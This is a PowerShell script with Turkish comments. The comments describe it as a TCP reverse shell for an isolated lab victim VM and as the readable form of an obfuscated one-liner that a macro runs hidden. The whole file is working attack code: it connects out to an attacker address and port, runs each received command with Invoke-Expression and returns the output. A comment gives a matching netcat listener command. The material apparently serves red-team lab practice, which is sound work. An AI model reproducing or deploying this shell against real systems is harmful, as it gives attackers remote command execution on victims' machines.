# =====================================================================
#  PowerShell TCP reverse shell — SADECE izole lab kurban VM'inde.
#  Bu, makrodaki obfuscated tek-satırın okunabilir hâli (referans/rapor için).
#  Makro bunu parçalara bölüp gizli çalıştırır (T1059.001 + T1027).
#
#  $Attacker = saldırgan Kali IP'si. Kali'de dinle:  nc -lvnp 4443
# =====================================================================
$Attacker = "192.168.4.155"
$Port     = 4443

$client = New-Object System.Net.Sockets.TCPClient($Attacker, $Port)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535 | ForEach-Object { 0 }

while (($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0) {
    $data    = (New-Object System.Text.ASCIIEncoding).GetString($bytes, 0, $i)
    $result  = (Invoke-Expression $data 2>&1 | Out-String)
    $sendbk  = $result + "PS " + (Get-Location).Path + "> "
    $sendbyte = ([System.Text.Encoding]::ASCII).GetBytes($sendbk)
    $stream.Write($sendbyte, 0, $sendbyte.Length)
    $stream.Flush()
}
$client.Close()
